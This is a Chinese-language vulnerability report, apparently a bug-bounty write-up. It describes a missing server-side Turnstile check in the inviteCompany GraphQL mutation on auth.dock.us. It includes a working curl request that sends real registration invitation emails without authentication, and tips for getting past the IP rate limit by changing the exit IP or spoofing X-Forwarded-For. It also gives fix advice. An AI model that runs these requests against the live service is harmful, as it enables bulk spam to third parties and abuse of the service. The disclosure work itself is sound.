# Dock.us auth 站 inviteCompany 未校验 Turnstile（空 token 匿名放行）

## 0. 结论速览
- 入口：`POST https://auth.dock.us/api/graphql`，GraphQL operation `inviteCompany`
- 缺陷：前端用 Cloudflare Turnstile 做提交前校验，**服务端不校验 `turnstileToken`**
- 效果：匿名（无 Cookie/无 Token）传空 token 即返回 `true` 并**真实发出注册邀请邮件**
- 影响：向任意**非免费邮箱域**批量发送 Dock 品牌注册邀请邮件（垃圾邮件骚扰 / 注册资源滥用）
- 上限：**不构成**权限提升、数据读取、会话获取；也**不能**借此绕过发布门 / 建租户（建租户必须先拿到邮件里的 `/register/company/<token>`）

## 1. 前置条件
1. `auth.dock.us` 存活，`/api/graphql` 可直连（无需代理即可，注意本机代理可能污染直连：curl 加 `--noproxy '*'`）。
2. 无需任何 Cookie、Authorization、账号。
3. 需要一个**非免费邮箱域**的地址（企业/自控域）；gmail.com、outlook.com 等免费域走服务端静态黑名单，返回 `false`。
4. 前端指纹（用于确认是对的目标）：注册页 `useInviteCompanyMutation` 绑定 Turnstile sitekey `0x4AAAAAAE0N50nfQh8himQ3`，且未拿到 token 时提交按钮不可用 —— 这就是「校验只在客户端」的直接证据。

## 2. 复现请求（核心：turnstileToken 传空串）

```http
POST /api/graphql HTTP/1.1
Host: auth.dock.us
Content-Type: application/json

{"query":"mutation($email:String!,$onboarding:Boolean,$returnTo:String,$turnstileToken:String){inviteCompany(email:$email,onboarding:$onboarding,returnTo:$returnTo,turnstileToken:$turnstileToken)}","variables":{"email":"qa111@example-corp.com","onboarding":true,"returnTo":"https://auth.dock.us/register/company","turnstileToken":""}}
```

一行版：

```bash
curl -sS --noproxy '*' -X POST 'https://auth.dock.us/api/graphql' \
  -H 'Content-Type: application/json' \
  --data '{"query":"mutation($email:String!,$onboarding:Boolean,$returnTo:String,$turnstileToken:String){inviteCompany(email:$email,onboarding:$onboarding,returnTo:$returnTo,turnstileToken:$turnstileToken)}","variables":{"email":"qa111@example-corp.com","onboarding":true,"returnTo":"https://auth.dock.us/register/company","turnstileToken":""}}'
```

预期：

```json
HTTP 200
{"data":{"inviteCompany":true}}
```

## 3. 判据 / 对照

| 动作 | 预期 | 说明 |
|---|---|---|
| 空 `turnstileToken` + 非免费域邮箱 | `{"data":{"inviteCompany":true}}` | 漏洞成立：服务端放行且真实发信 |
| 同参数，`email` 改 `qa*@gmail.com` / `qa*@outlook.com` | `{"data":{"inviteCompany":false}}` | 免费域静态黑名单生效 → 排除「无脑返回 true」的假阳性 |
| 连续快速调用约 10~12 次（同邮箱域） | `{"errors":[{"message":"Too many sign-up attempts. Try again later.","extensions":{"code":"RATE_LIMITED"}}],"data":null}`，响应头 `Retry-After: 3081` | 唯一防护 = 按 IP 的概率性限流，**不是**人机校验 |

限流触发后不是漏洞失效：等待 Retry-After（约 50 分钟）或更换真实出口 IP 后可再次复现。

## 4. 常见失败原因（排错表）
- 返回 `false` 而不是报错：换成了免费邮箱域（gmail/outlook 等），换自控企业域再测。
- 一直 `RATE_LIMITED`：当前出口 IP 已进熔断（含一次性邮箱域的实验会更快触发），换出口或等 Retry-After。
- 用一次性邮箱（mail.tm / 1secmail）验证收信：本目标会直接限流，且实验期内 `/messages` 始终 `totalItems=0`，1secmail API 已 404 —— **不要**用一次性邮箱做「是否真发信」的判据，用自控企业域。
- 伪造 `X-Forwarded-For`：实测概率性绕过（true/limited 交替，第 9 次 TLS `UNEXPECTED_EOF`），不稳定，不要当正式绕过手段。
- 想拿 Cookie/会话：全链路无回显、无 Set-Cookie，此路必然空手。

## 5. 边界（已证否的方向，别再投入）
- **借邀请信建租户 / 绕 `allowPublishingProjects=false`**：`registerNewCompany` 只接受邮件内 `/register/company/<token>`，不接受已登录会话；没有邮件 token 就断链。
- 转化为账号、数据读取、脚本驻留：均无。

## 6. 修复建议
1. 服务端强制校验 Turnstile：调用 siteverify，校验 secret / hostname / action，失败直接拒绝。
2. 限流改为「邮箱域 + 邮箱地址 + 可信真实客户端 IP」（取边缘可信头 `cf-connecting-ip` / `x-real-ip`，不要信客户端可伪造的 `X-Forwarded-For`），并加指数退避。
3. 邀请接口加域名白名单（仅企业域）+ 每域每日发信上限 + 审计日志。
4. 统一错误提示，避免把「域黑名单」与「已发信」区分出来。

## 7. 证据
- 2026-11-11 14:13~14:20 GMT，无 Cookie，经平台记录代理：
  - `qa111@acme-testcorp.com` → `true`（流量快照 1794407073-0235）
  - `qa*@example.net` / `example.com` / `proton.me` / `inboxes.com` → 均 `true`
  - `qa*@gmail.com` / `outlook.com` → `false`
  - 约 10~12 次后 → `RATE_LIMITED`，`Retry-After: 3081`（流量快照 1794407127-0262）
- 复测脚本：`/opt/artex/data/tasks/30/i16909/invite2.py`、`probe.py`、`p5.py`、`p6.py`、`p7.py`
